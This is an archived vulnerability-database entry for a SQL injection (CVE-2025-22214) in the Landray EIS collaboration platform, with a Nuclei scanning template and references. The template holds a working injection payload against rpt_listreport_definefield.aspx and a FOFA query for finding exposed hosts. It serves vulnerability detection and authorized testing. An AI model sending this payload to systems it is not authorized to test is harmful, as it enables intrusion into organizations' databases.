---
title: 'landray-eis-sqli: Landray EIS - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: landray
product: 蓝凌EIS智慧协同平台
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/landray/landray-eis-sqli.yaml
biupoc_url: https://poc.biu.life/ti/f-jR6pIsFj_NoABYq1dWsNTM1b0O2TPnG7yHfxvBGuczwAL0SAA6sPwX9U-9EICnN608fQGg7WwBa-azhkC-y2Q
references:
- https://s4e.io/tools/landray-eis-sqli
- https://github.com/advisories/GHSA-33c4-c7ch-qm8j
- https://vuldb.com/?id.289935
- https://www.tenable.com/cve/CVE-2025-22214
- https://nvd.nist.gov/vuln/detail/CVE-2025-22214
- https://cert.kenet.or.ke/cve-2025-22214-landray-eis-web-application-sql-injection
- https://devhub.checkmarx.com/cve-details/cve-2025-22214/
- https://s4e.io/tools/landray-eis-sql-6454
- https://security-tracker.debian.org/tracker/CVE-2025-22214
---

# landray-eis-sqli: Landray EIS - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/f-jR6pIsFj_NoABYq1dWsNTM1b0O2TPnG7yHfxvBGuczwAL0SAA6sPwX9U-9EICnN608fQGg7WwBa-azhkC-y2Q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：蓝凌EIS智慧协同平台
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Landray's smart collaboration platform EIS has a very rich collection of modules to meet the needs of organizations and enterprises in knowledge, collaboration, and project management system construction. There is a SQL injection vulnerability in the rpt_listreport_definefield.aspx interface of Landray EIS smart collaboration platform

## PoC

```yaml
id: landray-eis-sqli

info:
  name: Landray EIS - SQL Injection
  author: DhiyaneshDK
  severity: high
  description: |
    Landray's smart collaboration platform EIS has a very rich collection of modules to meet the needs of organizations and enterprises in knowledge, collaboration, and project management system construction. There is a SQL injection vulnerability in the rpt_listreport_definefield.aspx interface of Landray EIS smart collaboration platform
  reference:
    - https://github.com/wy876/POC/blob/main/%E8%93%9D%E5%87%8CEIS%E6%99%BA%E6%85%A7%E5%8D%8F%E5%90%8C%E5%B9%B3%E5%8F%B0rpt_listreport_definefield.aspx%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md?plain=1
  classification:
    cpe: cpe:2.3:a:landray:landray_office_automation:*:*:*:*:*:*:*:*
    cwe-id: CWE-89
  metadata:
    verified: true
    max-request: 1
    vendor: landray
    product: landray_office_automation
    fofa-query: app="Landray-OA系统"
  tags: landray,eims,sqli,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/SM/rpt_listreport_definefield.aspx?ID=2%20and%201=@@version--+"

    matchers:
      - type: word
        words:
          - "Microsoft SQL Server"
          - "SqlException"
        condition: and
# digest: 490a004630440220476b7ba82d44eeb5ab72ab981a8b240e77abccb93621e5b2385778f819f74e8002203f5a3e5faaf2657a094d2bb0c198d23739d230ea75bbe775c4ef94ee6aa9b59b:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_landray-eis-sqli-landray-eis-sql-injection.yaml`](../../pocs/2025/2025_landray-eis-sqli-landray-eis-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/landray/landray-eis-sqli.yaml
- https://s4e.io/tools/landray-eis-sqli
- https://github.com/advisories/GHSA-33c4-c7ch-qm8j
- https://vuldb.com/?id.289935
- https://www.tenable.com/cve/CVE-2025-22214
- https://nvd.nist.gov/vuln/detail/CVE-2025-22214
- https://cert.kenet.or.ke/cve-2025-22214-landray-eis-web-application-sql-injection
- https://devhub.checkmarx.com/cve-details/cve-2025-22214/
- https://s4e.io/tools/landray-eis-sql-6454
- https://security-tracker.debian.org/tracker/CVE-2025-22214
